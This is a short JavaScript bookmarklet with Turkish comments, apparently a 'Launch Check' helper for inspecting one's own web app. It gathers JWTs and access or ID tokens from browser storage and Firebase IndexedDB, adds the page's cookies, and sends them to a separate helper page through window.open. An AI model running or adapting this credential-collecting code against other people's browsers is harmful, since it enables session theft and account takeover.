// Launch Check yardımcı kodu (bookmarklet). Okunabilir tutulur: kullanıcı ne çalıştırdığını görebilsin.
// Yer tutucu "__HELPER_URL__" sunucuda JSON kaçışlı yardımcı sayfa adresiyle değiştirilir (helper.py).
// Test: apps/web/tests/bookmarklet.test.ts bu dosyayı sahte depolarla çalıştırır.
(async () => {
  const found = [];
  const jwt = /^[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$/;
  const keys = ["access_token", "accessToken", "idToken", "id_token", "token", "jwt"];
  const add = (v) => { if (typeof v === "string" && v.length >= 20 && v.length <= 8192
    && !found.includes(v)) found.push(v); };
  const walk = (o, d) => { if (!o || typeof o !== "object" || d > 3) return;
    for (const k of Object.keys(o)) { const v = o[k];
      if (keys.includes(k) && typeof v === "string") add(v); else walk(v, d + 1); } };
  const scan = (v) => { if (typeof v !== "string") return walk(v, 0);
    if (jwt.test(v)) return add(v); try { walk(JSON.parse(v), 0); } catch (e) {} };
  for (const s of [localStorage, sessionStorage]) {
    for (let i = 0; i < s.length; i++) scan(s.getItem(s.key(i)));
  }
  try {
    const db = await new Promise((ok, no) => { const r = indexedDB.open("firebaseLocalStorageDb");
      r.onsuccess = () => ok(r.result); r.onerror = no; });
    if (db.objectStoreNames.contains("firebaseLocalStorage")) {
      const rows = await new Promise((ok) => { const q = db.transaction("firebaseLocalStorage")
        .objectStore("firebaseLocalStorage").getAll(); q.onsuccess = () => ok(q.result || []); });
      rows.forEach((r) => walk(r, 0));
    }
  } catch (e) {}
  const data = { origin: location.origin, tokens: found.slice(0, 8), cookie: document.cookie };
  window.open("__HELPER_URL__#" + encodeURIComponent(JSON.stringify(data)), "_blank");
})();
